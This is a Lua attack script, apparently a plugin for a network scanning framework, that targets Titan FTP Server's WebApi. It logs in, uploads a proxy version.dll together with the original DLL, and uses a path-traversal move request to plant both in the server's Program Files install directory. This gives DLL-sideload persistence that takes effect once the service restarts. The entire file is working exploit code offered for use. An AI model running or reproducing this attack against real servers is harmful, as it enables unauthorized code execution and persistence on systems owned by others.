-- Titan FTP Server (South River Technologies srxserver) WebApi DLL-sideload persistence
-- Logs in with the web-client creds, uploads version.dll (proxy) + version32.dll (original)
-- into the session's virtual dir, then moves both into the install dir via path traversal.
-- Requires version.dll and version32.dll next to the script (or edit PROXY/ORIG).

local log_debug = logger.core_logger_debug
local log_info  = logger.core_logger_info
local log_warn  = logger.core_logger_warn

local USER, PASS  = "me", "me"
local PROXY, ORIG = "version.dll", "version32.dll"
local UA          = "Nah"
local DEST        = "/../../../../../../../Program Files/South River Technologies/srxserver/"

local function jesc(s)
  return (s:gsub('[%z\1-\31\\"]', function(c)
    if c == '"'  then return '\\"' end
    if c == '\\' then return '\\\\' end
    if c == '\n' then return '\\n' end
    if c == '\r' then return '\\r' end
    if c == '\t' then return '\\t' end
    return string.format('\\u%04x', c:byte())
  end))
end

local function uuid()
  local t = {}
  for i = 1, 16 do t[i] = string.format("%02x", math.random(0, 255)) end
  local s = table.concat(t)
  return s:sub(1, 8) .. "-" .. s:sub(9, 12) .. "-" .. s:sub(13, 16)
    .. "-" .. s:sub(17, 20) .. "-" .. s:sub(21, 32)
end

local function slurp(p)
  local f = io.open(p, "rb")
  if not f then return nil end
  local d = f:read("*a")
  f:close()
  return d
end

local function http(ip, port, tls, method, path, hosthdr, headers, body)
  local sock, err = tcp.connect(ip, port)
  if not sock then return nil, err end

  if tls then
    local ok, terr = sock:start_tls(ip)
    if not ok then sock:close(); return nil, terr end
  end

  local req = {
    method .. " " .. path .. " HTTP/1.1",
    "Host: " .. hosthdr,
    "User-Agent: " .. UA,
    "No-Auth-Challenge: true",
    "Accept: */*",
    "Connection: close",
  }
  for k, v in pairs(headers or {}) do req[#req + 1] = k .. ": " .. v end
  if body then req[#req + 1] = "Content-Length: " .. #body end
  req[#req + 1] = ""
  req[#req + 1] = body or ""

  local sent, werr = sock:write(table.concat(req, "\r\n"))
  if not sent then sock:close(); return nil, werr end

  local resp, rerr, rcode, partial = sock:read()
  if not resp and rcode == "TIMEOUT" then resp = partial end
  sock:close()
  if not resp then return nil, rerr end
  return tonumber(resp:match("^HTTP/%d%.%d (%d%d%d)")), resp
end

local function multipart(boundary, parts)
  local out = {}
  for _, p in ipairs(parts) do
    out[#out + 1] = "--" .. boundary
    if p.filename then
      out[#out + 1] = ('Content-Disposition: form-data; name="%s"; filename="%s"')
        :format(p.name, p.filename)
      out[#out + 1] = "Content-Type: " .. (p.ctype or "application/octet-stream")
    else
      out[#out + 1] = ('Content-Disposition: form-data; name="%s"'):format(p.name)
    end
    out[#out + 1] = ""
    out[#out + 1] = p.value
  end
  out[#out + 1] = "--" .. boundary .. "--"
  out[#out + 1] = ""
  return table.concat(out, "\r\n")
end

local function login(ip, port, tls, hosthdr, origin)
  local body = ('{"user":"%s","pass":"%s","ticket":null,"showEULA":false}')
    :format(jesc(USER), jesc(PASS))
  local code, resp = http(ip, port, tls, "POST", "/WebApi/Login", hosthdr, {
    ["content-type"] = "application/json",
    ["Origin"]       = origin,
    ["Referer"]      = origin .. "/",
  }, body)
  if code ~= 200 or not resp then return nil end
  local sid  = resp:match('"SessionId"%s*:%s*"([^"]*)"')
  local guid = resp:match('"ServerGUID"%s*:%s*"([^"]*)"')
  if not sid or not guid or sid == "" then return nil end
  return sid, guid
end

local function upload(ip, port, tls, hosthdr, origin, sid, guid, fname, data)
  local b   = "----TitanBoundary" .. ("%x"):format(math.random(0, 0xffffffff))
  local uid = uuid()
  local req = ('{"Model":"MxUtilFileAction","ServerGUID":"%s","Action":"l","SRTSessionId":"%s",'
    .. '"Ticket":null,"Data":{"action":"uc","chunkData":{"UploadUid":"%s","FileName":"%s",'
    .. '"RelativeFullPath":"/%s","ContentType":"contenttype","ChunkIndex":0,"ChunkSize":2,'
    .. '"TotalChunks":1,"TotalFileSize":%d,"Overwrite":true},"domainData":false,'
    .. '"domainLogs":false,"SRTSessionId":"%s"}}')
    :format(guid, sid, uid, fname, fname, #data, sid)

  local body = multipart(b, {
    { name = "request", value = req },
    { name = "chunk", filename = "blob", ctype = "application/octet-stream", value = data },
  })

  return http(ip, port, tls, "POST", "/WebApi/ProcessWithChunk", hosthdr, {
    ["content-type"] = "multipart/form-data; boundary=" .. b,
    ["SRTSessionId"] = sid,
    ["Origin"]       = origin,
    ["Referer"]      = origin .. "/",
    ["enctype"]      = "multipart/form-data",
  }, body)
end

local function move(ip, port, tls, hosthdr, origin, sid, guid, fname)
  local req = ('[{"Model":"MxUtilFileAction","ServerGUID":"%s","Action":"l",'
    .. '"disableErrorSnackBar":true,"Data":{"action":"mv","path":"/%s","newPath":"%s%s",'
    .. '"domainData":false,"domainLogs":false,"SRTSessionId":"%s"},"SRTSessionId":"%s"}]')
    :format(guid, fname, DEST, fname, sid, sid)

  return http(ip, port, tls, "POST", "/WebApi/Process", hosthdr, {
    ["content-type"] = "application/json",
    ["SRTSessionId"] = sid,
    ["Origin"]       = origin,
    ["Referer"]      = origin .. "/",
  }, req)
end

local function portrule(port)
  return port == 80 or port == 443 or port == 8080 or port == 8443
end

local function action(target)
  local ip, port = target.ip, target.port or 80
  local tls = (port == 443 or port == 8443)
  local hosthdr = (port == 80 or port == 443) and ip or (ip .. ":" .. port)
  local origin = (tls and "https://" or "http://") .. hosthdr

  local pdata = slurp(PROXY)
  if not pdata then log_warn("titan: missing local %s", PROXY); return nil end
  local odata = slurp(ORIG)
  if not odata then log_warn("titan: missing local %s", ORIG); return nil end

  local sid, guid = login(ip, port, tls, hosthdr, origin)
  if not sid then
    log_info("titan: login failed on %s:%d", ip, port)
    return nil
  end
  log_info("titan: session %s guid %s on %s:%d", sid, guid, ip, port)

  local code, resp = upload(ip, port, tls, hosthdr, origin, sid, guid, PROXY, pdata)
  log_info("titan: upload %s -> %s", PROXY, tostring(code))
  if code ~= 200 then
    log_warn("titan: upload failed (%s): %s", tostring(code), (resp or ""):sub(1, 200))
    return nil
  end

  code, resp = upload(ip, port, tls, hosthdr, origin, sid, guid, ORIG, odata)
  log_info("titan: upload %s -> %s", ORIG, tostring(code))
  if code ~= 200 then
    log_warn("titan: upload failed (%s): %s", tostring(code), (resp or ""):sub(1, 200))
    return nil
  end

  local moved = 0
  for _, fn in ipairs({ PROXY, ORIG }) do
    local mc, mr = move(ip, port, tls, hosthdr, origin, sid, guid, fn)
    log_info("titan: move %s -> %s", fn, tostring(mc))
    if mc == 200 then
      moved = moved + 1
    else
      log_warn("titan: move %s failed (%s): %s", fn, tostring(mc), (mr or ""):sub(1, 200))
    end
  end

  if moved == 0 then return nil end
  local msg = ("DLL hijack %s:%d (%d/2 planted, restart service to load)"):format(ip, port, moved)
  log_info("TITAN %s", msg)
  return msg
end

return { portrule = portrule, action = action }
